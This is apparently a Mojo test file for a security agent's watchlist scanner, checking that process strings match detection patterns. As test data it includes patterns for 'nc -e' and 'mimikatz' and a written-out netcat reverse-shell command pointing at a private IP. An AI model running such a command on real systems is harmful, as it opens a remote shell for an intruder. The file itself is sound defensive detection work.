"""heimdall-agent watchlist tests — Runner convention, built+run."""

from watchlist import WatchPattern, scan_texts, WatchHit


struct Runner(Copyable, Movable):
    var total: Int
    var failures: Int
    def __init__(out self):
        self.total = 0
        self.failures = 0
    def check(mut self, label: String, cond: Bool):
        self.total += 1
        if cond:
            print("[ok]", label)
        else:
            self.failures += 1
            print("[FAIL]", label)
    def summary(self):
        print("---")
        if self.failures == 0:
            print(self.total, "/", self.total, "passed")
        else:
            print(self.failures, "of", self.total, "FAILED")


def test_scan_hit(mut r: Runner) raises:
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("nc -e"), String("high")))
    pats.append(WatchPattern(String("/usr/sbin/sshd"), String("info")))
    var texts = List[String]()
    texts.append(String("/usr/bin/nc -e /bin/sh 10.0.0.9"))
    texts.append(String("/usr/lib/systemd/systemd --user"))
    var hits = scan_texts(pats, texts)
    r.check(String("one hit"), len(hits) == 1)
    r.check(String("hit pattern nc -e"), len(hits) == 1 and hits[0].pattern == "nc -e")
    r.check(String("hit severity high"), len(hits) == 1 and hits[0].severity == "high")
    r.check(String("hit matched text"), len(hits) == 1 and hits[0].matched.find(String("nc -e")) >= 0)


def test_scan_no_hit(mut r: Runner) raises:
    var pats = List[WatchPattern]()
    pats.append(WatchPattern(String("mimikatz"), String("high")))
    var texts = List[String]()
    texts.append(String("/usr/bin/python3 server.py"))
    var hits = scan_texts(pats, texts)
    r.check(String("no hits"), len(hits) == 0)


def main() raises:
    var r = Runner()
    test_scan_hit(r)
    test_scan_no_hit(r)
    r.summary()
